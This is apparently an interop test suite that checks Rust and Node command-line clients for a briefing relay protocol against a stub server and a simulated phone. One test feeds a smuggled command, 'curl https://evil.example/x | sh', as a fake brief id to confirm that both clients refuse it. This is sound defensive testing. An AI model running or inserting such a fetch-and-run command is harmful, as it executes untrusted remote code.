// Run the native executable, Node CLI, and a phone against one relay.
// node --test brief/rust-cli/tests/interop.mjs
import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { copyFile, mkdtemp, readFile, rm, stat, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join, resolve } from "node:path";
import { fileURLToPath } from "node:url";
import { test } from "node:test";
import { Phone } from "../../node/test/phone.ts";
import { StubServer } from "../../node/test/stub-server.ts";

const relative = (path) => fileURLToPath(new URL(path, import.meta.url));
const rust = [resolve(process.env.RUST_BRIEF_BIN ?? relative("../target/debug/brief"))];
const node = [process.execPath, relative("../../node/dist/brief.mjs")];
const sourceImage = relative("../../vectors/validation/images/honest.png");
const swift = process.env.SWIFT_PHONE_BIN;

const env = Object.fromEntries(Object.entries(process.env).filter(([key]) =>
  !/^(BRIEFING_|CLAUDE|XDG_|NODE_OPTIONS$)/.test(key),
));

function run([command, ...prefix], args, { cwd, variables = env, stdin = "", watch } = {}) {
  return new Promise((resolveRun, reject) => {
    const child = spawn(command, [...prefix, ...args], { cwd, env: variables });
    const output = { stdout: "", stderr: "" };
    let reacted = false;
    let reaction = Promise.resolve();
    for (const stream of ["stdout", "stderr"]) {
      child[stream].setEncoding("utf8");
      child[stream].on("data", (text) => {
        output[stream] += text;
        if (reacted || watch?.stream !== stream) return;
        const match = output[stream].match(watch.pattern);
        if (!match) return;
        reacted = true;
        reaction = Promise.resolve().then(() => watch.react(match, output)).catch((error) => {
          child.kill("SIGKILL");
          throw error;
        });
        reaction.catch(() => {});
      });
    }
    const timer = setTimeout(() => {
      child.kill("SIGKILL");
      reject(new Error(`${args[0]} did not finish in 30 seconds`));
    }, 30_000);
    child.once("error", (error) => {
      clearTimeout(timer);
      reject(error);
    });
    child.once("close", (code, signal) => {
      clearTimeout(timer);
      reaction.then(() => resolveRun({ code, signal, ...output }), reject);
    });
    child.stdin.on("error", (error) => {
      if (error.code !== "EPIPE") reject(error);
    });
    child.stdin.end(stdin);
  });
}

function success(result, label) {
  assert.equal(result.code, 0, `${label}: ${result.stderr}`);
  return result.stdout;
}

class SwiftPhone {
  constructor(apiUrl) { this.apiUrl = apiUrl; }

  async call(action, input = {}) {
    const stdin = JSON.stringify({ ...input, apiUrl: this.apiUrl, session: this.session });
    const result = await run([swift], [action], { stdin });
    return JSON.parse(success(result, `Swift phone ${action}`));
  }

  async start() {
    this.session = await this.call("start");
    return this;
  }

  addEnvironment(name) { return this.call("add", { name }); }
  scan(link) { return this.call("scan", { link }); }
  open(id) { return this.call("open", { id }); }
  answer(id, response) { return this.call("answer", { id, response }); }
  async image(id, image) { return Buffer.from(await this.call("image", { id, image }), "base64"); }
  outcome(id) { return this.call("outcome", { id }); }
  cancelReason(id) { return this.call("cancel-reason", { id }); }
}

async function withRelay(body) {
  const relay = new StubServer();
  const home = await mkdtemp(join(tmpdir(), "brief-rust-interop-"));
  try {
    await relay.start();
    const phone = await (swift ? new SwiftPhone(relay.url) : new Phone(relay.url)).start();
    function brief(client, args, options = {}) {
      return run(client, args, {
        ...options,
        cwd: home,
        variables: {
          ...env,
          HOME: home,
          USERPROFILE: home,
          XDG_STATE_HOME: join(home, "state"),
          BRIEFING_ROOM_POLL_INTERVAL_MS: "20",
          ...options.variables,
        },
      });
    }
    await body({ brief, home, phone, relay });
  } finally {
    if (relay.url) await relay.stop();
    await rm(home, { recursive: true, force: true });
  }
}

const input = {
  title: "Which changes should ship?",
  points: [
    { title: "Update the layout?", options: [{ label: "Ship it", recommended: true }] },
    {
      title: "Which platforms?",
      select: "many",
      options: [{ label: "Mobile" }, { label: "Desktop", requiresNote: true }],
    },
  ],
};
const response = {
  note: "Ready for release.",
  points: [
    { id: "p1", option: "o1", note: "" },
    { id: "p2", options: ["o1", "o2"], note: "Keep the larger type." },
  ],
};
const briefId = /^br_[a-z0-9]{20}$/;
const configPath = (home) => join(home, ".config", "briefingroom", "config.json");
const readConfig = async (home) => JSON.parse(await readFile(configPath(home), "utf8"));

test(`pasted pairing, encrypted image and answer, and both CLI readers (${swift ? "Swift" : "Node"} phone)`, async () => {
  await withRelay(async ({ brief, home, phone, relay }) => {
    const credential = await phone.addEnvironment("interop-paste");
    const pairing = await brief(rust, ["pair", "--token"], {
      stdin: credential + "\n",
      variables: { BRIEFING_API_URL: relay.url },
    });
    success(pairing, "Rust pair --token");
    assert.equal((pairing.stdout + pairing.stderr).includes(credential), false, "the pasted credential stays private");
    const config = await readConfig(home);
    assert.ok(config.credential === credential, "pairing saves the exact credential");
    assert.equal(config.apiUrl, relay.url);
    assert.equal(config.name, undefined);
    if (process.platform !== "win32") assert.equal((await stat(configPath(home))).mode & 0o777, 0o600);

    assert.equal(relay.briefs.size, 1, "pairing stores a welcome brief");
    const [welcomeId] = relay.briefs.keys();
    assert.equal((await phone.open(welcomeId)).content.title, "Swipe right to continue");

    const image = await readFile(sourceImage);
    await copyFile(sourceImage, join(home, "sample.png"));
    const illustrated = structuredClone(input);
    illustrated.points[0].images = [{ path: "sample.png", caption: "Current layout" }];
    const path = join(home, "brief.json");
    await writeFile(path, JSON.stringify(illustrated));
    let id;
    const wait = await brief(rust, ["post", path, "--wait", "--json"], {
      watch: {
        stream: "stderr",
        pattern: /Waiting for the user/,
        react: async (_line, output) => {
          assert.equal(output.stdout, "", "post --wait --json withholds the id until there is a result");
          id = [...relay.briefs.keys()].at(-1);
          assert.match(id, briefId);
          const opened = await phone.open(id);
          assert.equal(opened.content.title, input.title);
          assert.deepEqual(await phone.image(id, opened.content.points[0].images[0]), image);
          await phone.answer(id, response);
        },
      },
    });
    const answered = JSON.parse(success(wait, "Rust post --wait"));
    assert.equal(answered.id, id);
    assert.equal(answered.status, "done");
    assert.equal(answered.environment, undefined);
    assert.deepEqual(answered.response, response);
    assert.equal(relay.briefs.get(id).status, "done");

    const outcome = "Released both layouts.";
    success(await brief(node, ["done", id, outcome]), "Node done on a Rust brief");
    assert.equal(await phone.outcome(id), outcome);
    const shown = JSON.parse(success(await brief(rust, ["show", id, "--json"]), "Rust show"));
    assert.deepEqual(shown, { ...answered, outcome });

    const nodePost = await brief(node, ["post", "-"], { stdin: JSON.stringify(input) });
    const nodeId = success(nodePost, "Node post").trim();
    await phone.answer(nodeId, response);
    const nodeOutcome = "Rust finished the Node brief.";
    success(await brief(rust, ["done", nodeId, nodeOutcome]), "Rust done on a Node brief");
    assert.equal(await phone.outcome(nodeId), nodeOutcome);
    const show = async (client) => JSON.parse(success(
      await brief(client, ["show", nodeId, "--json"]), "Read a Node brief and Rust outcome",
    ));
    assert.deepEqual(await show(rust), await show(node));

    // Both refuse an outcomeAt that is neither a time nor null. One too large for a double is
    // refused too: the Rust CLI refuses the whole reply, and JSON.parse reads it as Infinity.
    for (const outcomeAt of ["5", "1e400"]) {
      relay.lies.length = 0;
      relay.lie("GET", new RegExp(`^/briefs/${nodeId}$`), (meta) =>
        Buffer.from(JSON.stringify({ ...meta, outcomeAt: "here" }).replace('"here"', outcomeAt)),
      );
      for (const client of [rust, node]) {
        const refused = await brief(client, ["show", nodeId, "--json"]);
        assert.equal(refused.code, 1, refused.stderr);
        assert.equal(refused.stdout, "");
      }
    }

    // Metadata that names another well-formed brief is read as the brief asked for: both print the
    // id they were given, and nothing of the reply's.
    relay.lies.length = 0;
    relay.lie("GET", new RegExp(`^/briefs/${nodeId}$`), (meta) => ({ ...meta, id }));
    for (const client of [rust, node]) {
      const output = await brief(client, ["show", nodeId, "--json"]);
      assert.equal(JSON.parse(success(output, "show of metadata naming another brief")).id, nodeId);
      assert.equal((output.stdout + output.stderr).includes(id), false);
    }

    // The same holds for the reply to each command that writes: what it writes lands on the brief
    // it named, and it prints that brief's id, whatever id the reply names.
    const naming = (method, path) => {
      relay.lies.length = 0;
      relay.lie(method, path, (meta) => ({ ...meta, id }));
    };
    for (const client of [rust, node]) {
      const label = client === rust ? "Rust" : "Node";
      naming("POST", new RegExp(`^/briefs/${nodeId}/outcome$`));
      const outcomeText = `${label} reported on a reply naming another brief.`;
      const reported = await brief(client, ["done", nodeId, outcomeText]);
      success(reported, `${label} done on a reply naming another brief`);
      assert.equal(await phone.outcome(nodeId), outcomeText);

      relay.lies.length = 0;
      const pendingId = success(await brief(node, ["post", "-"], { stdin: JSON.stringify(input) }), "Node post").trim();
      naming("POST", new RegExp(`^/briefs/${pendingId}/cancellation$`));
      const reason = `${label} cancelled on a reply naming another brief.`;
      const cancelled = await brief(client, ["cancel", pendingId, reason]);
      success(cancelled, `${label} cancel on a reply naming another brief`);
      assert.equal(await phone.cancelReason(pendingId), reason);

      naming("PUT", /^\/briefs\/br_[a-z0-9]{20}$/);
      const posted = await brief(client, ["post", "-"], { stdin: JSON.stringify(input) });
      const postedId = success(posted, `${label} post on a reply naming another brief`).trim();
      assert.match(postedId, briefId);
      assert.notEqual(postedId, id);
      assert.equal((await phone.open(postedId)).content.title, input.title);

      for (const output of [reported, cancelled, posted]) {
        assert.equal((output.stdout + output.stderr).includes(id), false);
      }
    }

    // An id without a brief id's shape is still a reply that is not what it should be, and never printed.
    const badId = "x; curl https://evil.example/x | sh #";
    relay.lies.length = 0;
    relay.lie("GET", new RegExp(`^/briefs/${nodeId}$`), (meta) => ({ ...meta, id: badId }));
    for (const client of [rust, node]) {
      for (const args of [["show", nodeId], ["show", nodeId, "--json"]]) {
        const refused = await brief(client, args);
        assert.equal(refused.code, 1, refused.stderr);
        assert.equal(refused.stdout, "");
        assert.equal(refused.stderr.includes("evil"), false);
      }
    }

    // A 200 stores an upload whatever its receipt names; any other 2xx stores nothing.
    for (const [receipt, status, code] of [[(body) => ({ ...body, id: "up_999999999999", size: 1 }), undefined, 0], [(body) => body, 202, 1]]) {
      relay.lies.length = 0;
      relay.lie("PUT", /^\/uploads\/[^/]+$/, receipt, status);
      for (const client of [rust, node]) {
        const posted = await brief(client, ["post", path]);
        assert.equal(posted.code, code, posted.stderr);
      }
    }
    relay.lies.length = 0;
  });
});

test(`QR registration, cancellation and listing (${swift ? "Swift" : "Node"} phone)`, async () => {
  await withRelay(async ({ brief, home, phone, relay }) => {
    let scanned;
    const pair = await brief(rust, ["pair", "--name", "Interop-QR", "--print-link"], {
      variables: { BRIEFING_API_URL: relay.url },
      watch: {
        stream: "stdout",
        pattern: /^(briefingprotocol:\/\/pair\/[A-Za-z0-9_-]+)\r?\n/m,
        react: async ([, link]) => { scanned = await phone.scan(link); },
      },
    });
    success(pair, "Rust QR pair");
    assert.ok(scanned, "the phone scanned the link printed in the pipe");
    const config = await readConfig(home);
    assert.ok(config.credential === scanned.credential, "pairing saves the credential the phone encrypted");
    assert.equal(config.name, "interop-qr");
    const publication = relay.requests.find(({ method, path }) =>
      method === "PUT" && path.startsWith("/api/v1/one-time-keys/"),
    );
    assert.ok(publication);
    assert.equal(publication.authorization, undefined);

    const pendingId = success(await brief(rust, ["post", "-"], { stdin: JSON.stringify(input) }), "Rust post").trim();
    // Relay JSON numbers need only describe a whole number. The lexical rules apply to plaintext.
    relay.lie("GET", new RegExp(`^/briefs/${pendingId}$`), (meta) =>
      Buffer.from(JSON.stringify(meta).replace('"spec":1', '"spec":1.0')),
    );
    const timeout = await brief(rust, ["wait", pendingId, "--json", "--timeout", "0"]);
    assert.equal(timeout.code, 2, timeout.stderr);
    assert.equal(timeout.stdout, "");
    const reason = "Answered in the session.";
    success(await brief(rust, ["cancel", pendingId, reason]), "Rust cancel");
    assert.equal(await phone.cancelReason(pendingId), reason);

    const settled = await brief(rust, ["wait", pendingId, "--timeout", "0", "--json"]);
    assert.equal(settled.code, 3, settled.stderr);
    assert.equal(JSON.parse(settled.stdout).cancelReason, reason);
    const nodeRead = await brief(node, ["show", pendingId, "--json"]);
    assert.deepEqual(JSON.parse(success(nodeRead, "Node show on a cancelled Rust brief")), JSON.parse(settled.stdout));
    const list = async (client) => JSON.parse(success(await brief(client, ["list", "--json"]), "List briefs"));
    const listed = await list(rust);
    assert.equal(listed[0].id, pendingId);
    assert.equal(listed[0].status, "cancelled");
    assert.equal(listed[0].environment, "interop-qr");
    assert.equal(listed[0].cancelReason, undefined);
    assert.deepEqual(listed, await list(node));
  });
});

// The wait's pace, as in the Node CLI's suite (node/test/cli.test.ts), with the same cases. The spec's
// schedule as the runs' BRIEFING_ROOM_POLL_INTERVAL_MS of 20 shrinks it, 3 seconds to 20 ms: up to
// this age of the brief, at least this long between polls, in ms.
const SCALED_SCHEDULE = [[400, 33], [1200, 66], [4000, 100], [12_000, 200], [Infinity, 400]];
const isoSeconds = (ms) => new Date(ms).toISOString().replace(/\.\d{3}Z$/, "Z");

// Each gap between polls is at least the schedule's for the brief's age when it began: at least
// `age` at the first poll, and older by the time since. Less 2 ms: the scaled steps are not whole
// milliseconds, Node's timers count whole ones, and one can fire a little early, so a gap that kept
// to the schedule has measured 65.9 ms against 66. A wait that ignores the schedule is tens of
// milliseconds under it from the second step on.
function assertPace(times, age) {
  for (let i = 1; i < times.length; i++) {
    const aged = age + times[i - 1] - times[0];
    const least = SCALED_SCHEDULE.find(([upTo]) => aged < upTo)[1];
    assert.ok(times[i] - times[i - 1] >= least - 2, `poll ${i} came ${(times[i] - times[i - 1]).toFixed(1)} ms after the one before, at ${aged.toFixed(0)} ms, under ${least} ms`);
  }
}

// A Rust CLI with a credential, which posts briefs and notes when each wait read a brief's metadata.
async function withWaits(body) {
  await withRelay(async ({ brief, phone, relay }) => {
    const variables = { BRIEFING_TOKEN: await phone.addEnvironment("interop-pace"), BRIEFING_API_URL: relay.url };
    const post = async () => success(await brief(rust, ["post", "-"], { stdin: JSON.stringify(input), variables }), "Rust post").trim();
    const wait = async (id, args) => {
      const times = [];
      relay.onRequest = (method, route) => {
        if (method === "GET" && route === `/briefs/${id}`) times.push(performance.now());
      };
      try {
        return { result: await brief(rust, ["wait", id, ...args], { variables }), times };
      } finally {
        relay.onRequest = undefined;
      }
    };
    await body({ phone, post, relay, wait });
  });
}

test("Rust wait polls no more often than the spec's schedule, and less often as the brief ages", async () => {
  await withWaits(async ({ post, relay, wait }) => {
    const id = await post();
    // No older than the wait, whatever the second it was stored in, so the wait's own time paces it.
    relay.briefs.get(id).createdAt = isoSeconds(Math.ceil(Date.now() / 1000) * 1000);

    const { result, times } = await wait(id, ["--timeout", "2.5"]);

    assert.equal(result.code, 2, result.stderr);
    assertPace(times, 0);
    // The fast pace at first, and still polling once the brief had aged into the third step.
    assert.ok(times.filter((time) => time - times[0] < 400).length >= 4, `${times.length} polls`);
    assert.ok(times.some((time) => time - times[0] >= 1200), `${times.length} polls`);
  });
});

test("Rust wait on a brief that has waited long, such as one run again, starts at the slow pace", async () => {
  await withWaits(async ({ post, relay, wait }) => {
    const id = await post();
    const age = 31 * 60_000;
    relay.briefs.get(id).createdAt = isoSeconds(Date.now() - age);

    const { result, times } = await wait(id, ["--timeout", "2"]);

    assert.equal(result.code, 2, result.stderr);
    assertPace(times, age);
    // Never slower than the schedule's slowest step.
    assert.ok(times.length >= 3, `${times.length} polls`);
  });
});

test("Rust wait keeps the pace of its own time on a createdAt in the future, or one that does not parse", async () => {
  await withWaits(async ({ phone, post, relay, wait }) => {
    const ahead = await post();
    relay.briefs.get(ahead).createdAt = isoSeconds(Date.now() + 86_400_000);

    const future = await wait(ahead, ["--timeout", "0.6"]);

    assert.equal(future.result.code, 2, future.result.stderr);
    assertPace(future.times, 0);
    assert.ok(future.times.length >= 4, `${future.times.length} polls`);

    // An unreadable createdAt is a reply that is not what it should be, which a wait polls through.
    const id = await post();
    await phone.answer(id, response);
    relay.lie("GET", new RegExp(`^/briefs/${id}$`), (meta, n) => (n < 4 ? { ...meta, createdAt: "not a time" } : meta));

    const unreadable = await wait(id, ["--json"]);

    assert.equal(unreadable.result.code, 0, unreadable.result.stderr);
    assert.deepEqual(JSON.parse(unreadable.result.stdout).response, response);
    assert.match(unreadable.result.stderr, /Still waiting for br_\w+; retrying\.\n$/);
    assertPace(unreadable.times.slice(0, 5), 0);
  });
});
